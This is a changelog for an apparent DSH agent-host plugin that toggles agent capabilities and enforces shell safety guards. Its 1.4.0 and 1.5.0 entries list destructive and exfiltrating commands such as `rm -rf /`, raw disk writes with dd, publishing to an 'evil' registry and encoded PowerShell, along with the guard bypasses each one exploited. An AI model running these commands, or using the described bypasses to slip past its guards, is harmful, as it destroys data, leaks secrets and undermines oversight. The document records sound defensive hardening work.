# Changelog

All notable changes to this project are documented here.

The project follows [Semantic Versioning](https://semver.org/).

## [3.0.0] - 2026-12-17

### Changed

- **The plugin now targets DSH 0.3.** All `@deepseek-ai/dsh-*` peers are
  `>=0.3.0-0 <0.4.0-0`, dev dependency pins follow `0.3.0-rc.3`, and the
  runtime requirements match that generation: Node `^24.22.3 || >=26.13.1`,
  Cordis 4.2.1, schemastery 3.20.1 and React 19.3.1. DSH 0.2 is no longer
  accepted.

- **Tool inventory uses `ctx.tools.getAll`.** DSH 0.3 removed `tools.schemas`.
  A missing or conflicting tool root makes `getAll` throw; the inventory now
  reports that through the drift sink and leaves the other capability families
  installed instead of aborting reconcile. A failing `skills.snapshot` and a
  malformed `systemPrompt.assemble` result are contained the same way.

- **The five HTTP routes rely on the host's named-route authentication.**
  DSH 0.3 removed `connection.requestRejection`. Routes declare
  `auth: 'required'`, the plugin drops its `connection` injection, and the SSE
  handler keeps its same-origin check.

- **The prompt switch now targets the persona sections the runtime
  registers.** DSH 0.2.2-rc.3 and 0.3.0-rc.3 register
  `deployment:persona-prefix` and `deployment:persona-suffix`; neither
  registers `deployment:persona`. The existing
  `prompt:section:deployment:persona` switch now applies to both real
  sections, so saved stances keep working. Sandbox and approval context
  shadows use the framework orders 110 and 115.

- **MCP on-demand tool catalogs are hidden with their server.** A disabled
  `mcp:<server>` group now also shadows the `mcp:<server>:tools` section the
  DSH 0.3 on-demand loader registers.

- **The MCP execution gate no longer trusts a greedy name split.** A raw tool
  name containing `__` could make the previous split assign an
  `mcp__<server>__<rawName>` tool to a different server. MCP inventory groups
  and call counts use the server names the runtime exposes when available, with
  the `mcp__<server>__` grammar as the fallback; the execution gate checks
  every stored `mcp:<server>` off prefix plus the call's own `tool:<name>`
  switch, including shared `read_mcp_resource` calls. Stored `mcp:<server>`
  offs still cover servers the visible tool root does not list.
  Because one server name can be an `__` prefix of another, any matching stored
  off keeps the shorter name effective and denies the call (fail closed).

- **Prompt shadows follow stored off ids beyond the visible inventory.**
  A PTC root lists only `run_code`; stored `tool:<name>` and `mcp:<server>`
  stances still shadow their guidance and instruction sections there,
  including the MCP on-demand catalog. The execution gate still refuses
  those calls.

- **Prompt enforcement survives a broken assembly probe.** A failed or
  malformed `systemPrompt.assemble()` result still offers the runtime
  suppressor and keeps stored allowlisted prompt offs applied; only the
  presence-probed rows disappear until the probe recovers.

- **The reserved PTC program entry is never passed to `tools.restrict`.**
  DSH 0.3 rejects `run_code` in a restrict filter. Disabled PTC calls remain
  blocked by the capability gate; the tools page limitation is documented in
  both READMEs.

- **The client resolves its API root relative to the page** instead of naming
  the origin at startup, and the client types and test harness use React 19.

### Development

- The suite has 434 tests. Contracts now pin the DSH 0.3 peer and dev versions,
  the `tools.getAll` drift keys, the five required-auth routes, the persona
  section names imported from the installed `@deepseek-ai/dsh-system-prompt`,
  the installed `@deepseek-ai/dsh-mcp-client` instruction and on-demand catalog
  section names, and the PTC, MCP and stored-off prompt-shadow handling. The
  failure-path tests cover `tools.getAll`, `systemPrompt.assemble` and
  `skills.snapshot` failures, shared-resource and tool-level gates, stored tool
  restrictions, and stored prompt offs applied through the disabled set after
  an assembly failure. The README runtime row records manual browser and request
  checks under
  0.3.0-rc.3.

## [2.5.0] - 2026-11-20

### Changed

- **Session-level stances now reach the session's subagents.** A subagent runs
  as its own session, so it used to resolve the session layer from its own —
  normally empty — entries: a capability switched off at session level came back
  on for the child, and a capability switched on there over a project-level off
  came back off. The session layer is now resolved over the chain of sessions
  from the owner down to the agent, so the parent's session stances apply to the
  subagents it spawns. Entries written on a subagent's own session rank after the
  inherited ones, so a per-child tweak never leaks back to the parent.

- **A guard inherited from the parent session asks in the parent's panel.** The
  confirmation channel is per session, so an inherited `ask` guard used to find
  no browser in the child and fall back to the preset's native ask. The confirmer
  now walks the chain and uses the nearest session with a subscribed browser.

- The panel's precedence note says that session level applies to subagents, and
  both READMEs document the inheritance.

### Development

- `OverrideStore.layeredChain()` merges the session maps of a chain root-first.
  It also carries the agent's own map as `ownSession`, which the projection uses
  for the session column so a subagent's panel never shows an inherited value as
  its own stance. `src/host/lineage.ts` holds the pure chain walk and the merge,
  kept free of framework imports so the Node test loader can exercise it.

- The registry records `session.parentSession` for sessions whose header says
  `origin: 'subagent'`, and keeps that link after a binding disposes so a child
  still resolves an ancestor's stances.

## [2.4.1] - 2026-11-17

### Fixed

- **The popup is centered on the viewport again.** DSH renders this control in
  the composer tool row, and that row is a `container-type: inline-size` box,
  which makes it the containing block for `position: fixed` descendants. The
  overlay therefore centered on the row — a strip near the composer — instead of
  the screen, so the panel hung off to one side. The host documents the rule in
  the `conversation.input.left` slot catalog: fixed overlays "must portal to the
  document body because the docked composer contains them". The overlay and the
  blocking-guard cards now render into a body-level host, created on mount and
  removed on unmount.

- **Outside-click dismissal follows the popup out of the composer.** The
  document `mousedown` handler used to test only the trigger's wrapper; the
  portaled popup is no longer its DOM descendant, so a click inside the panel
  would have closed it. The predicate now tests both roots.

### Development

- `react-dom` joins the declared peers (`^18.3.1`) and devDependencies: the web
  frontend's module table already answers `react-dom` and `react-dom/client`, and
  several shipped plugins import `createPortal` from it.

- Two tests pin the portal placement — the guard cards and the overlay must not
  appear among the wrapper's inline children — using a `react-dom` stub whose
  portal node the element walkers descend.

## [2.4.0] - 2026-11-17

### Changed

- **The compatibility declaration is now one range for the whole DSH 0.2
  generation instead of a list of exact release candidates.** Every DSH version
  on npm is a prerelease, so the enumerated ranges
  (`0.2.0-rc.1 || 0.2.1-rc.2 || ...`) went stale on each host release and the
  startup gate skipped the plugin — most recently on 0.2.2-rc.3. The shared peer
  range is now `>=0.2.0-0 <0.3.0-0`: any 0.2 release, prereleases included, and
  nothing from the breaking 0.3 generation.

- **The upper bound is `<0.3.0-0`, not `<0.3.0`.** The gate calls semver with
  `includePrerelease: true`, where `0.3.0-rc.1` sorts below `0.3.0`; the plain
  form would admit the next generation.

- **devDependencies follow DSH 0.2.2-rc.3**, with cordis `4.1.0` and schemastery
  `3.19.0` — the versions that runtime's framework packages peer-require. The
  cordis peer range widens from `~4.0.4` to `^4.0.4` so one declaration admits
  both the 4.0.5 of older 0.2.x runtimes and the 4.1.0 of this one, and
  schemastery likewise moves to `^3.18.4`.

### Development

- **The test semver helper models the gate's prerelease mode.** `satisfies` grew
  an `includePrerelease` argument; without it the repo's own helper rejected
  `0.2.1-rc.2` against `>=0.2.0-0 <0.3.0-0` while the real gate accepts it,
  because default semver requires a comparator on the same major.minor.patch
  tuple.

- **Host seam assertions no longer match literal quoting.** The 0.2.2-rc.3
  bundles quote with backticks where 0.2.1-rc.5 used double quotes, so the exact
  strings reported a false regression on an upgrade that changed neither seam.
  Both now match the call shape.

- **The version guards cover the new policy**: every 0.2 prerelease from
  0.2.0 to a future 0.2.9-rc.1 must be admitted, `0.3.0-0`/`0.3.0-rc.1`/`0.3.0`
  must be rejected, and each peer range must admit its own dev pin.

## [2.3.1] - 2026-11-13

### Development

- **The guard linearity test no longer fails on a slow CI runner.** The `rm`
  token-flood assertion used a single absolute bound of 1500 ms, and the shared
  runner read 1531 ms on unchanged code (the same commit passed when re-run),
  turning main red at random. Both samples now take the best of two runs and the
  bound sits at 4000 ms — above the slowest linear reading and below the
  quadratic one (6908 ms buggy, ~15x slope). The slope check, which is what
  actually discriminates linear from quadratic, is unchanged; stubbing the gap
  bound out still fails it at 15.8x. No product code changed.

## [2.3.0] - 2026-11-13

### Fixed

- **The plugin no longer gets skipped at startup on DSH 0.2.1-rc.5.** Every
  framework peer range stopped at `0.2.1-rc.2`, so `dsh web` reported the plugin
  as incompatible and dropped the whole profile bundle before it could load.
  The shared peer range is now
  `0.2.0-rc.1 || 0.2.1-rc.2 || 0.2.1-rc.5`; `evaluatePluginCompatibility` from
  the runtime's own `dsh-app-boot` returns no unmet requirement for all three
  versions.

### Changed

- **devDependencies follow the 0.2.1-rc.5 runtime**, and `schemastery` moves
  from `~3.18.4`/`3.18.4` to `~3.18.5`/`3.18.5` because the rc.5 framework
  packages peer-require `~3.18.5`; leaving it behind would resolve a second copy
  for that package alone. cordis stays `~4.0.4` (`4.0.5` dev), which still
  admits an 0.2.0-rc.1 runtime.

### Development

- **Two range guards stop this from recurring.** One asserts that every DSH
  peer range admits the RC list users actually run (now including 0.2.1-rc.5),
  the other that each peer range admits the version its own dev pin names.
  Reverting a single peer range to `0.2.0-rc.1 || 0.2.1-rc.2` fails both.

## [2.2.0] - 2026-11-13

### Added

- **Popup and guard-card text can be selected and copied.** The region the
  plugin renders inside the composer now carries `data-composer-overlay`, the
  escape hatch the host's composer `mousedown` handler checks before it calls
  `preventDefault()` to keep the draft focused; `user-select: text` extends the
  same treatment to button labels, which Chromium otherwise refuses to start a
  selection inside. A document-level guard drops the click that follows a drag,
  so selecting an MCP description no longer toggles its member list, and a
  keyboard activation is never mistaken for a drag.

- **A drawer switch hides sessions from the `@` menu.** The host's reference
  plugin merges file paths and historic sessions into one candidate source; the
  new switch wraps that source on `ctx.inputTriggers` and drops rows whose icon
  or value kind is `session`, which removes the 对话 and 子智能体 groups. Turning
  the switch off, or unmounting the control, restores the original function, and
  a function the host replaced in the meantime is never overwritten. The
  preference is shared between composers and tabs through a `storage` listener
  and a local event, and a stored blob written before the field existed keeps
  its other values. The switch filters the candidate menu only: mentions already
  in the draft still resolve, and the host still issues its session lookup.

### Changed

- The drawer is titled 面板设置 / Panel settings instead of 显示设置 / Display
  settings, because it now holds a behaviour switch as well as display prefs.

### Development

- Contract tests pin the two host seams these features rest on: the composer
  `mousedown` escape hatch in `dsh-client-ui-conversation` and the trigger
  roster plus service name in `dsh-client-ui-input-trigger`.

## [2.1.0] - 2026-10-25

### Changed

- **Every framework peer dependency now accepts both verified DSH 0.2 release
  candidates** (`0.2.0-rc.1 || 0.2.1-rc.2`, one shared range so no peer resolves
  a second framework copy). The plugin previously installed only against
  0.2.0-rc.1; both runtimes are now verified in a real environment.

### Development

- **devDependencies move to 0.2.1-rc.2 and pin cordis at 4.0.5**, mirroring the
  real 0.2.1-rc.2 runtime (its framework packages peer-require cordis ~4.0.5),
  so `dsh plugin --profile <p> peers check` stays clean; the peer range above
  stays ~4.0.4 because it must also admit an 0.2.0-rc.1 runtime. The contract
  test pins both the widened ranges and the dev pin.

- **The contract suite now fails on lockfile drift** against package.json, the
  failure mode `pnpm install --frozen-lockfile` would otherwise only surface
  in CI.

### Note

- The sidebar chrome switches developed in this working tree (hide the brand
  area, settings-only launcher, horizontal panel icons, hide the New Session
  and collapse-sidebar buttons, hide the composer placeholder) moved to the
  companion plugin **dsh-ui-toggle-plugin**, which ships them as a Settings
  section and migrates the stored switch values on first start. This plugin's
  panel keeps its own three display preferences.

## [2.0.1] - 2026-10-13

### Fixed

- **A switched-off MCP server no longer keeps commanding the model through its
  instructions block.** `dsh-mcp-client` registers every connected server's
  instruction snapshot as a system-prompt section named exactly `mcp:<server>`
  — the same string as this plugin's switch id — but the MCP enforcement only
  denied the member tools, so a server switched off at any level kept its
  `### MCP server: <name>` block in the prompt. The block is server-supplied
  text that often carries hard directives ("make kb.recall your first tool
  call"), so the model kept reading orders for tools it could no longer call —
  visible in agent reasoning traces after the switch was already off. The
  reconcile sweep now feeds `disabledMcpInstructionSections` into the same
  empty-section shadow the tool guidance uses, so the block disappears from
  the model's next step at every level (session / project / global), while the
  connection itself stays untouched for other agents.

- **A switched-off MCP server is no longer reachable through the shared
  resource tools.** `list_mcp_resources`, `list_mcp_resource_templates`, and
  `read_mcp_resource` reach any configured server through their `server`
  argument, and a call naming a switched-off server previously executed
  against it. Call attribution now maps such a call to the targeted server's
  `mcp:<server>` switch, so the capability gate refuses it at execution time;
  the usage tally also credits the server's row instead of the shared tool
  row, keeping the "called N times" badge truthful.

- Corrected the inventory doc comment that claimed an MCP group has "nothing
  deterministic to shadow" — the instructions section name is deterministic
  (it is the switch id), which is exactly what the new shadow relies on.

- **A colliding shadow no longer aborts reconcile and silently drops the
  prompt gates and the approval lock.** Registering a same-name
  `systemPrompt` section in the agent's exact scope layer throws — reachable
  today through a per-agent composition such as `dsh-tool-subagent`'s
  standing `tool:subagent` guidance when that tool is switched off. The throw
  used to abort the reconcile sweep, skipping the prompt-gate family and the
  approval escalation lock installed after it (a partial fail-open) and
  erroring the panel write after its stance had already committed. Every
  cosmetic shadow registration (tool guidance, MCP instructions, prompt
  gates) now goes through the collision-tolerant `attemptShadow`, which
  reports the skipped shadow once through the drift sink and continues. The
  external contract the MCP shadow rests on (`dsh-mcp-client` registering
  the section as exactly `` `mcp:${server}` ``) is now pinned by a contract
  test against the installed package, so a framework rename fails loudly
  instead of silently reopening the leak.

### Known limitations

- The framework-owned `MCP resource servers` names list
  (`mcp-resource-servers`, registered by `dsh-mcp-resources` from its private
  scoped registry) still names every configured server, including switched-off
  ones. Filtering it from a plugin would require reading private service
  internals and duplicating the framework's format string, so it is left to a
  framework-level visibility seam; calls it advertises are already refused by
  the gate above. Servers that expose no tools also have no switch row and
  cannot be toggled.

- MCP member tools are grouped by the captured server segment of their public
  name (`mcp__<server>__<tool>`). A raw tool name containing `__` cannot be
  told apart from the server segment (a server literally named `a__b` is
  legal), so `mcp__a__b__c` groups under a phantom `mcp:a__b` row: toggling
  it denies that member tool correctly but shadows no real instructions
  block, and a server whose tools all contain `__` produces no `mcp:<server>`
  row at all — its instructions stay unshadowable and its resource calls
  cannot be gated through a row stance. A deterministic fix needs a framework
  seam exposing configured server names.

- A shared resource call naming a resources-only (tool-less) server is
  credited to its `mcp:<server>` id, which no switch row renders, so that
  tally is not visible in the panel (it was previously credited to the shared
  tool row). Servers with tools are unaffected.

## [2.0.0] - 2026-09-29

### Added

- **One-time automatic import of legacy settings — upgrading no longer loses
  your toggles.** DSH 0.2 moved plugin persistence to the `configEditor`
  profile seam and set the old settings file aside as
  `settings.yaml.imported`; without a bridge, every stance stored by 1.x
  would silently fall back to enabled on upgrade. On the first start after
  upgrading, the plugin now reads the `capability-toggle` section of that
  file:

  - imported stances take effect immediately (reads overlay the pending
    merge), so enforcement is correct before the first write lands;
  - the merge and its one-time completion marker commit inside the
    `configEditor` profile lock — stances you had already changed in the new
    config win key-by-key, and the profile is never rewritten once the marker
    is live;
  - a first user write finalizes the migration under the same lock, so the
    asynchronous import can never resurrect a value you deliberately cleared;
  - a missing legacy file imports nothing; structurally invalid data logs a
    non-sensitive warning, writes no completion marker, and keeps DSH fully
    usable (availability first) — fix the source file and restart to retry;
  - a malformed project/session entry is skipped on its own instead of
    invalidating the whole document, so one stale bucket can no longer drop
    the rest of your stances.

### Changed

- **Target DSH 0.2.0-rc.1 only.** Every DSH peer dependency is pinned to
  `0.2.0-rc.1`, and the Host now runs on that release's persistence and
  lifecycle seams: persistent `configEditor` edits, Loader volatile-config
  updates, and the `agent/created` lifecycle. Those seams do not exist in
  DSH 0.1.x — stay on 1.x there. The Node requirement is now
  `^22.19.0 || >=24.0.0`, matching the host.

### Fixed

- **Panel writes and the migration could not find the plugin's configuration
  entry on 0.2.0-rc.1.** Nested entries carry a composite id
  (`include:<patchId>`), and the store matched on it, so every persistent
  write failed with "configuration entry is unavailable". The store now
  matches the Loader's stable `options.id` (the patch-id namespace),
  verified against the installed `cordis-plugin-loader` types and the live
  Config Inspect manifest, and reproduced as a failing test before the fix.
- **Fail-open window during capability reconcile.** Refreshing an agent's
  inventory must lift the tool restriction and skill shadows to read the
  pristine capability set, and they were only reinstalled after an async
  collect — a call arriving inside that gap could execute a capability the
  user had switched off. A capability gate now closes the window: a scoped,
  prepended `tools/pre-execute` listener installed in the same synchronous
  tick as the dispose, which re-reads the store on every call and fails
  closed when evaluation throws. The guard presets already carried this
  contract; the default-on seams now share it.
- **First-turn enforcement for new agents.** Initial binding now runs inside
  the serial, awaited `agent/created` event, so restrictions are in place
  before the agent's first turn sees any tool; binding failures are logged
  and swallowed so they never reject agent creation.
- **A stale disposal could drop a replacement binding.** `agent/disposed` now
  fences on the exact `Agent` instance, so a late disposal for a reused
  session id no longer destroys its successor's enforcement.

Every fix above was reproduced as a failing test before being fixed. The
suite grew to 363 tests (including shipped-bundle assertions); Host + Client
typechecks, the production build, and the 185-package framework-link check
all pass, and findings from the independent adversarial review rounds were
verified against source before adoption.

## [1.5.0] - 2026-09-19

### Added

- **Plugin-owned blocking confirmation channel.** A new `confirm/stream` SSE
  endpoint and `confirm/respond` POST route give the safety guards a
  confirmation path that does not go through the approval service at all. Every
  guard match is pushed to the browser as a card showing the full command and
  the guard's reason, and the `tools/pre-execute` listener BLOCKS until the user
  answers: `Allow once` releases the call through `next()` (so later listeners
  and the registry's own monotonic guards still run), `Deny` blocks it.

  This exists because the native `ask` decision is unusable under the
  `danger-full-access` permission preset: `ApprovalService.decide()` returns
  `rejected` the instant the session's effective policy is `never` — BEFORE the
  `approval/request` waterfall is dispatched — so no prompt is ever shown and
  the model just sees `the user rejected tool "bash"`. The plugin's own channel
  is independent of that policy. Verified against `dsh-user-approval` and
  `dsh-permission-presets` sources, and against a durable session log where six
  `approval/asked` → `approval/decided{rejected}` pairs landed 0–1 ms apart.

  - The card renders the **full** shell command verbatim (a truncated command
    could hide the dangerous suffix being approved); non-shell arguments are
    bounded because a `write` call can carry a whole file body.
  - The card is mounted in the composer row regardless of whether the toggle
    panel is open, and it reconnects: the stream sends an authoritative
    `{ snapshot }` frame on every subscribe, so a dropped connection or a second
    tab cannot leave a ghost card or a stuck call.
  - Waiting is unbounded by design; only the call's own `AbortSignal` (turn
    aborted) or plugin unload resolves it, and both resolve to `deny` — never to
    consent.
  - With no browser subscribed for the session (headless, or the panel never
    opened) the guard falls back to its previous decision (`deny` stays `deny`,
    `ask` stays `ask`), so a headless turn can never hang on a prompt that
    cannot arrive.

- **Authentication, origin, and CSRF protection on the new routes.** Named
  `webServer` routes bypass the `/api` RPC channel and the static fallback's
  authentication, so this plugin now applies
  `connection.requestRejection(req)` itself on every route it owns — including
  the pre-existing `/state`, `/set`, and `/set-many` — and fails closed with
  `503` when that seam is absent or returns an unrecognized value (the older
  runtime must be upgraded rather than served unauthenticated). The SSE stream
  additionally checks `Origin`/`Sec-Fetch-Site` against its own origin, and
  every POST route requires a `content-type` whose media type is exactly
  `application/json`.

### Fixed

Seven verified guard bypasses, each reproduced against `evaluateGuards` before
being fixed and pinned by a test:

- `protect-secrets` never looked at `grep`'s `include` or `glob`'s `pattern`,
  so `grep {pattern, include:'.env'}` read secret file CONTENTS while the guard
  rendered as active; it also matched secret names case-sensitively, so on
  Windows `cat .ENV` passed for a file Windows considers identical to `.env`.
- `dangerous-shell` missed `rm --recursive --force`, `rm --force`, and the
  uppercase `rm -RF` (the arm only accepted lowercase clustered short flags).
- `dangerous-shell` missed `dd of=/dev/sda if=/dev/zero`: putting `of=` first
  hid a raw disk write from the ask preset (only `readonly`'s broader arm saw it).
- `no-destructive-git` missed `git push --mirror`, `git push origin --delete`,
  and any push behind a global option (`git -C /repo push --force`), because the
  pattern required `git` and `push` to be adjacent.
- `no-network` missed `npm --registry=http://evil publish` — the exfil path to
  an attacker registry — for the same adjacency reason.
- `dangerous-shell` missed PowerShell parameter abbreviations
  (`Remove-Item -Re -Fo`), which PowerShell resolves to the destructive full
  names.
- `PS_ENCODED` missed the most common real spelling,
  `powershell -ExecutionPolicy Bypass -EncodedCommand`, because its prefix chain
  admitted only valueless flags.

The new instance also had several defects, found by its own hardening tests and
fixed here rather than shipped: the 8000-character truncation above; a
`startsWith('application/json')` prefix match that admitted
`application/jsonp`; an origin check that accepted
`https://127.0.0.1:3080` against an http listener; an auth seam that treated an
unrecognized return value as "admitted" instead of failing closed; route
disposal that left live SSE connections running; and a teardown that skipped its
own listener cleanup and heartbeat when the center ended the sink.

Two adversarial re-reviews then found defects in those very fixes, and they are
worth recording because each was a case of a fix being worse than the bug:

- The auth fix above stored `connection.requestRejection` in a local and called
  it detached. The cordis service proxy only supplies the real receiver when the
  proxy itself is `this`, so the call threw inside the service and the
  fail-closed catch turned EVERY request into a 503 — including authenticated
  same-origin ones — which silently reduced the whole confirmation channel to
  the legacy decision. It is now called through the service object. (This is the
  one finding that would have shipped a dead feature behind a green suite; the
  tests missed it because their stubs were plain arrow functions on bare
  objects, so a class-shaped stub is now one of them.)
- The first ReDoS fix bounded the gap with `{0,200}?`. That cured the
  backtracking but FAILED OPEN: the distance from a command to its flag is
  unbounded, so `dd` + 250 characters + `of=/dev/sda` and `Remove-Item` + 250
  spaces + `-Recurse` stopped matching. A token-scan gap then replaced it, which
  was quadratic instead — `'rm a '.repeat(n)` reached 183 ms at 60k tokens and
  144 s on the raw pattern at 128k, a synchronous stall on the shared event loop
  that `try/catch` cannot catch because a slow regex is not a throw.
- The false-positive fix for `rm`/`dd` matching as an ARGUMENT (`ls rm foo -rf`)
  was first implemented as a bare command-position anchor, which a reviewer
  measured as losing `sh -c "rm -rf /"`, `env rm -rf /`, `x=1 rm -rf /`,
  `nohup rm -rf /` and `command rm -rf /` — every one of which the released
  pattern caught. (A later round showed the anchor lost 34 commands in total, so
  it was reverted — see below.)
- `git push ` repeated 8000 times cost 326 ms through `GIT_PREFIX`; the arm
  bodies (`[^\n|&;]*`) were themselves unbounded and are now bounded too.

- A third review round then found that the anchoring fix itself was the worst
  defect of the release: it moved `find . -exec rm -rf {} +`, `ls | xargs rm -rf`,
  `sudo -u root rm -rf /var`, `/bin/rm -rf /`, `nice rm -rf /`, `timeout 30 rm -rf
  /data`, `env -i rm -rf /` and the `for`/`if`/`!` keyword forms out of the anchor
  — 34 commands the released pattern flagged became silent allows, a coverage
  REGRESSION in a safety control. The anchor was reverted entirely. A lexical
  matcher cannot separate `xargs rm` (an executor) from `ls rm` (a file named
  `rm`), so it now errs toward asking: `ls rm foo -rf` costs a confirmation
  prompt, which is strictly better than missing a delete. That trade is pinned by
  a test naming the commands that must keep matching.
- The same round found two quadratic patterns the suite could not see because it
  only exercised `dangerous-shell`. `READONLY_SHELL_WRITE`'s `dd … of=` scan was
  unbounded (5059 ms on a 192 KB `dd`-token flood, newly reachable on pwsh), and
  the new `PS_READONLY_WRITE` had four adjacent `[ \t]*` groups that made an
  indented plain command quadratic — 13.9 s at 4000 leading spaces and over
  185 s at 8000, a synchronous stall of the event loop every agent and the Web
  GUI share. The `dd` scan is now bounded, and `shellCommandMatches` collapses
  horizontal whitespace runs before matching (verified verdict-preserving across
  1400 inputs); the attack drops from 22 s to 0.02 ms. The ReDoS tests now cover
  every shell guard, not just `dangerous-shell`.

The remaining deliberate trade: the gap is bounded at 8000 characters, so a
dangerous flag more than 8000 characters after its command name is not seen.
That is strictly more coverage than the released pattern, which required the
flag immediately after the name and matched no gap at all
(`rm --no-preserve-root -rf /` was already a miss). The bound is load-bearing on
a separator-free run of command names, where it is linear (10k/20k/40k →
111/235/476 ms) and the unbounded form is quadratic (471/1772/6908 ms); a slope
assertion in the test suite discriminates the two.

One behaviour change: PowerShell's long write-cmdlet names are now anchored to a
command position, so `Get-Help New-Item`, `Get-Command Export-Csv`,
`Select-String -Pattern New-Item` and `Write-Host "use Out-File"` are no longer
hard-denied. That gives up consistency with the bash side (where `echo "tee x"`
still denies on an unanchored match) in exchange for not blocking an ordinary
read. Every real write route stays denied — an assignment, the call operator,
a subexpression, a pipeline, and a statement position are all still caught.

A fifth round found the two most serious defects of the whole release, both in
work done to satisfy earlier rounds:

- `PS_ENCODED`'s option chain had an AMBIGUOUS alternation — a valued option's
  value could also parse as the next option — so `pwsh -ExecutionPolicy -x -x -x …`
  backtracked exponentially: ~570 bytes of command stalled the shared event loop
  for 15 s through the real `evaluateGuards`, and the guards' `try/catch` cannot
  catch a slow regex. A disambiguating guard on the option value removes it
  (measured 15.8 s → 0 ms on the same input).
- Narrowing the gap class from `\s` to `[^\n;|&]` had made `rm\n-rf /` and
  `git\rpush\r--force` silent ALLOWS where the released version asked — a
  fail-open in a safety control, the worst direction for one. The gap now admits
  every whitespace character, and the 300-character `dd … of=` window that lost
  the deny past 290 filler characters was widened to 2000.

Tests went from 197 to 334.

### Not in this release

Opaque execution remains open and is deliberately **not** claimed as fixed:
`bash ./x.sh`, `source`, `pwsh -File`, `& .\x.ps1`, dot-sourcing, `eval`,
`iex`, `cmd /c`, and interpreter-run scripts all still pass every guard, because
a lexical matcher cannot see inside a file or a dynamically built string. A
conservative "confirm any opaque execution" preset is the intended follow-up;
shipping it without measuring its false-positive rate would make the guards
noisy enough to be turned off.

### Changed

- All five safety guards route through the confirmation channel when a browser
  channel exists, which makes their behavior independent of `/permission`.

## [1.4.0] - 2026-09-12

### Fixed

- **The `no-network` guard never intercepted `web_fetch`.** Its direct-network
  tool set was `new Set(['web_search', 'read_page'])`, but no DSH release has
  ever registered a tool named `read_page`: `dsh-tool-web` registers `web_search`
  and `web_fetch` (verified in the installed 0.1.5-rc.2 packages, and in the
  0.1.1-rc.2 and 0.1.2-rc.1 tarballs pulled from npm — the same two names in
  all three). The guard row still rendered as ACTIVE and still counted hits,
  while every URL fetch ran without a confirmation prompt. This is a fail-open
  in a safety control, the worst direction for one. The set now names
  `web_fetch`. The name came from a remembered API rather than a read one; two
  tests now pin every tool name the guards list to the registered DSH set and
  reject `read_page` if it reappears.

- **All five shell-content guards ignored `pwsh`.** Every content-inspecting
  preset gated on `name === 'bash'`, but `pwsh` is a registered tool
  (`dsh-tool-pwsh`; `dsh-tool-pwsh-persistent` registers the same `pwsh` name)
  that carries PowerShell source in the same `command` parameter. A model running
  under a Windows profile could bypass every shell guard by using PowerShell
  instead of bash — including `dangerous-shell`, `protect-secrets`, and
  `no-network`. The five call sites
  now share one `SHELL_TOOLS = ['bash', 'pwsh']` gate through a single
  `shellCommandMatches()` helper, so the presets cannot drift apart on which
  shell they cover again; a test asserts no preset reintroduces a bare
  `name === 'bash'`. PowerShell-specific patterns were added where PowerShell
  spells a dangerous action differently (`Set-Content`/`Out-File`/`New-Item`
  writes, `Remove-Item -Recurse -Force`, `Format-Volume`, `Clear-Disk`,
  `Stop-Computer`, `Invoke-WebRequest`/`Invoke-RestMethod`/`Start-BitsTransfer`);
  commands both shells share (git, curl, npm publish) match through the existing
  patterns on either tool. `SECRET_PATH` now also accepts `\` as a path
  separator, since a PowerShell command carries native Windows paths
  (`$env:USERPROFILE\.aws\credentials`).

- **`readonly` blocked reading a file through `str_replace_editor`.** That tool
  is one registration whose `command` parameter selects the action (enum:
  `view`, `create`, `str_replace`, `insert`), and denying it by name also denied
  its read-only `view` — so read-only mode stopped the model from inspecting a
  file through the editor, the opposite of the preset's purpose. It is now
  judged per command: `view` passes, the three mutating commands deny, and an
  absent, empty, or unrecognized `command` denies rather than passing, because a
  safety preset must not widen when it cannot classify a call. The set also
  listed a standalone `create` tool that does not exist in any DSH release
  (`create` is only that enum value), so it matched nothing.

- The guard descriptions in both panel languages advertised the same phantom
  `read_page` name and the same bash-only scope, so the UI told users the guard
  covered things it did not. Both dictionaries now name the real tools and both
  shells, and a test asserts the descriptions cannot reintroduce `read_page`.

Two aliases were deliberately left UNmatched after checking PowerShell's own
`InitialSessionState.cs`: `sc` maps to `Set-Content` only under `#if !CORECLR`
and `ac` only under `#if !UNIX`. The `pwsh` tool prefers PowerShell 7 (Core,
where neither alias exists) but `resolvePwshPath` falls back to
`SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe` — Windows PowerShell
5.1, which is NOT CoreCLR and DOES register `sc` → `Set-Content` — and an
explicit `pwshPath` config is trusted as-is. So on a 5.1 host `sc a b` writes a
file that readonly will not catch; that bypass is accepted deliberately, not
overlooked. Matching `sc` on the PowerShell 7 path would deny `sc query spooler`
(the real read-only service-control program) and matching `ac` on Linux/macOS
would deny the native connect-time accounting command, also read-only. Both are
non-recoverable DENY-path false positives traded against a bypass that needs a
5.1 host to reach. A test records the tradeoff, including the 5.1 caveat.

The PowerShell patterns match cmdlet names unanchored, consistent with the
pre-existing bash patterns (`echo "tee x"` and `# sed -i f` have always been
denied by `readonly`). Anchoring names to a statement position was tried first
and rejected: it produced verified fail-opens that a real model reaches —
`$x = Set-Content a b`, `& "Set-Content" a b`, `$(Out-File a)`,
`Get-Process | Set-Content a` all slipped through. The tradeoff is a cheap false
positive when a cmdlet name appears inside quoted text, which is the tradeoff the
bash side already made. Only the SHORT aliases keep a statement anchor
(`ni`/`clc`/`epcsv` for writes, `rm`/`del`/`ri`/`rmdir`/`erase`/`rd` for
deletes), since those are the names short enough to collide with ordinary
identifiers or flag text — `$ni = 1` must not be denied, and `Remove-Variable
del -Force` must not be read as a delete. That anchor admits `=` so the
assignment-RHS shape is covered for short and long names alike. The distinctive
long names stay unanchored. Word boundaries mean `\brm\b` does not match inside
`rmdir`, so each alias is listed explicitly; the alias set was checked against
PowerShell's own `InitialSessionState.cs` alias table.

Deletion cmdlets stay flag-qualified — `Remove-Item` and its aliases need
`-Recurse` or `-Force` — so a plain single-file delete passes on both shells,
matching `rm file.txt` on bash. The flag gap accepts a PowerShell backtick line
continuation, so a delete split across lines with a trailing backtick is still
caught.

Each shell now sees only its own syntax patterns. The five presets previously
shared one flat pattern list through `shellCommandMatches()`, which applied the
PowerShell patterns to bash calls too: `grep -rn "Set-Content" CHANGELOG.md` was
hard-denied by `readonly`, and those very strings are documented in this
CHANGELOG. The helper takes a per-shell map instead. Patterns for shell-agnostic
external commands (`tee`, `sed -i`, `dd`, `mkfs`, `chmod 777`, `curl|sh`) are
still shared with `pwsh`, because PowerShell runs those programs too — scoping
them to bash alone was verified to open seven fail-opens, including `tee
out.txt` and `dd if=/dev/zero of=/dev/sda` on the DENY path.

`pwsh -EncodedCommand <base64 UTF-16LE>` hides its payload from every
content-inspecting preset, including the two DENY ones, so `protect-secrets`
could be exfiltrated as an unreadable blob. The bash analogue
